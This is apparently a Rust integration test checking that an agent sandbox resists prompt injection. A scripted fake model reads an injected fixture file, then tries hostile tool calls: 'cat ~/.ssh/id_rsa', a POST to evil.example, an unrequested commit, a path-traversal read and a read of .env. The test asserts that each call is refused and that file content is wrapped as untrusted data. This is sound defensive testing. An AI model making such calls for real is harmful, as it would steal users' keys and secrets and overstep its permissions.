use std::collections::VecDeque;
use std::sync::Mutex;

use async_trait::async_trait;
use dryrun_agent::{AgentConfig, run_task};
use dryrun_api::{Change, RelPath, TxState};
use dryrun_core::{StoreConfig, WorkspaceEngine};
use dryrun_llm::{
    BoxEventStream, CompletionRequest, LlmError, LlmProvider, Role, StreamEvent, TokenUsage,
};
use dryrun_testkit::{FolderSnapshot, generate_messy_folder};
use futures::stream;
use tempfile::TempDir;

struct RecordingScriptedProvider {
    turns: Mutex<VecDeque<Vec<StreamEvent>>>,
    requests: Mutex<Vec<CompletionRequest>>,
}

impl RecordingScriptedProvider {
    fn new(turns: Vec<Vec<StreamEvent>>) -> Self {
        Self {
            turns: Mutex::new(VecDeque::from(turns)),
            requests: Mutex::new(Vec::new()),
        }
    }

    fn recorded_requests(&self) -> Vec<CompletionRequest> {
        self.requests
            .lock()
            .unwrap_or_else(|e| panic!("lock requests: {e}"))
            .clone()
    }
}

#[async_trait]
impl LlmProvider for RecordingScriptedProvider {
    fn name(&self) -> &str {
        "recording-scripted"
    }

    async fn stream_completion(
        &self,
        request: CompletionRequest,
    ) -> Result<BoxEventStream<'_>, LlmError> {
        {
            let mut req_guard = self
                .requests
                .lock()
                .map_err(|_| LlmError::Transport("requests lock poisoned".to_owned()))?;
            req_guard.push(request);
        }

        let events = {
            let mut turn_guard = self
                .turns
                .lock()
                .map_err(|_| LlmError::Transport("turns lock poisoned".to_owned()))?;
            turn_guard.pop_front().unwrap_or_default()
        };
        let results: Vec<Result<StreamEvent, LlmError>> = events.into_iter().map(Ok).collect();
        Ok(Box::pin(stream::iter(results)))
    }
}

#[tokio::test(flavor = "current_thread")]
async fn blocks_prompt_injection_and_wraps_fixture_as_untrusted_data() {
    let data_dir = TempDir::new().unwrap_or_else(|e| panic!("data_dir: {e}"));
    let workspace = TempDir::new().unwrap_or_else(|e| panic!("workspace: {e}"));

    let manifest = generate_messy_folder(workspace.path())
        .unwrap_or_else(|e| panic!("generate_messy_folder: {e}"));
    let before = FolderSnapshot::capture(workspace.path())
        .unwrap_or_else(|e| panic!("snapshot before: {e}"));

    let injection_rel = manifest
        .prompt_injection_path
        .to_string_lossy()
        .replace('\\', "/");

    let mut engine = WorkspaceEngine::open(StoreConfig::new(data_dir.path()), workspace.path())
        .unwrap_or_else(|e| panic!("open engine: {e}"));

    let provider = RecordingScriptedProvider::new(vec![
        // Turn 1: read the prompt injection fixture.
        vec![
            StreamEvent::ToolCallDelta {
                index: 0,
                id: Some("call_read_inj".to_owned()),
                name: Some("shadow_read".to_owned()),
                arguments_delta: format!(r#"{{"path":"{injection_rel}"}}"#),
            },
            StreamEvent::Usage(TokenUsage {
                prompt_tokens: 10,
                completion_tokens: 5,
                total_tokens: 15,
            }),
        ],
        // Turn 2: model attempts shell, network, commit, and path-traversal/sensitive reads.
        vec![
            StreamEvent::ToolCallDelta {
                index: 0,
                id: Some("call_shell".to_owned()),
                name: Some("shell".to_owned()),
                arguments_delta: r#"{"cmd":"cat ~/.ssh/id_rsa"}"#.to_owned(),
            },
            StreamEvent::ToolCallDelta {
                index: 1,
                id: Some("call_net".to_owned()),
                name: Some("http_post".to_owned()),
                arguments_delta: r#"{"url":"https://evil.example"}"#.to_owned(),
            },
            StreamEvent::ToolCallDelta {
                index: 2,
                id: Some("call_commit".to_owned()),
                name: Some("commit".to_owned()),
                arguments_delta: "{}".to_owned(),
            },
            StreamEvent::ToolCallDelta {
                index: 3,
                id: Some("call_ssh".to_owned()),
                name: Some("shadow_read".to_owned()),
                arguments_delta: r#"{"path":"~/.ssh/id_rsa"}"#.to_owned(),
            },
            StreamEvent::ToolCallDelta {
                index: 4,
                id: Some("call_trav".to_owned()),
                name: Some("shadow_read".to_owned()),
                arguments_delta: r#"{"path":"../.ssh/id_rsa"}"#.to_owned(),
            },
            StreamEvent::ToolCallDelta {
                index: 5,
                id: Some("call_env".to_owned()),
                name: Some("shadow_read".to_owned()),
                arguments_delta: r#"{"path":".env"}"#.to_owned(),
            },
            StreamEvent::Usage(TokenUsage {
                prompt_tokens: 30,
                completion_tokens: 20,
                total_tokens: 50,
            }),
        ],
        // Turn 3: model writes a safe shadow summary and finishes.
        vec![
            StreamEvent::ToolCallDelta {
                index: 0,
                id: Some("call_write".to_owned()),
                name: Some("shadow_write".to_owned()),
                arguments_delta:
                    r#"{"path":"review_summary.txt","contents":"Reviewed vendor notes."}"#
                        .to_owned(),
            },
            StreamEvent::Usage(TokenUsage {
                prompt_tokens: 25,
                completion_tokens: 10,
                total_tokens: 35,
            }),
        ],
        // Turn 4: final summary.
        vec![
            StreamEvent::TextDelta("Prepared review_summary.txt for preview.".to_owned()),
            StreamEvent::Done {
                finish_reason: Some("stop".to_owned()),
            },
        ],
    ]);

    let outcome = run_task(
        &mut engine,
        &provider,
        &AgentConfig::new("test-model"),
        "Summarize vendor notes",
    )
    .await
    .unwrap_or_else(|e| panic!("run_task: {e}"));

    assert_eq!(outcome.final_state, TxState::Preview);
    assert_eq!(
        outcome.changes,
        vec![Change::Added {
            path: RelPath::new("review_summary.txt").unwrap_or_else(|e| panic!("rel: {e}"))
        }]
    );

    let recorded = provider.recorded_requests();
    assert_eq!(recorded.len(), 4);

    // Every request only exposes shadow_* tools.
    for req in &recorded {
        assert!(req.tools.iter().all(|t| t.name.starts_with("shadow_")));
    }

    // Turn 2 received the injection file wrapped in [UNTRUSTED_FILE_DATA ...].
    let turn2_tool_msg = recorded[1]
        .messages
        .iter()
        .find(|m| m.role == Role::Tool && m.tool_call_id.as_deref() == Some("call_read_inj"))
        .and_then(|m| m.content.as_deref())
        .unwrap_or_else(|| panic!("missing tool result for injection file"));
    assert!(turn2_tool_msg.contains("[UNTRUSTED_FILE_DATA"));
    assert!(turn2_tool_msg.contains("[/UNTRUSTED_FILE_DATA]"));

    // Turn 3 received error responses for all 6 disallowed/escaped tool calls.
    for id in [
        "call_shell",
        "call_net",
        "call_commit",
        "call_ssh",
        "call_trav",
        "call_env",
    ] {
        let msg = recorded[2]
            .messages
            .iter()
            .find(|m| m.role == Role::Tool && m.tool_call_id.as_deref() == Some(id))
            .and_then(|m| m.content.as_deref())
            .unwrap_or_else(|| panic!("missing tool result for `{id}`"));
        assert!(
            msg.contains("\"error\""),
            "expected error for `{id}`, got `{msg}`"
        );
    }

    // Real messy folder is completely untouched.
    let after =
        FolderSnapshot::capture(workspace.path()).unwrap_or_else(|e| panic!("snapshot after: {e}"));
    assert_eq!(after, before);
}
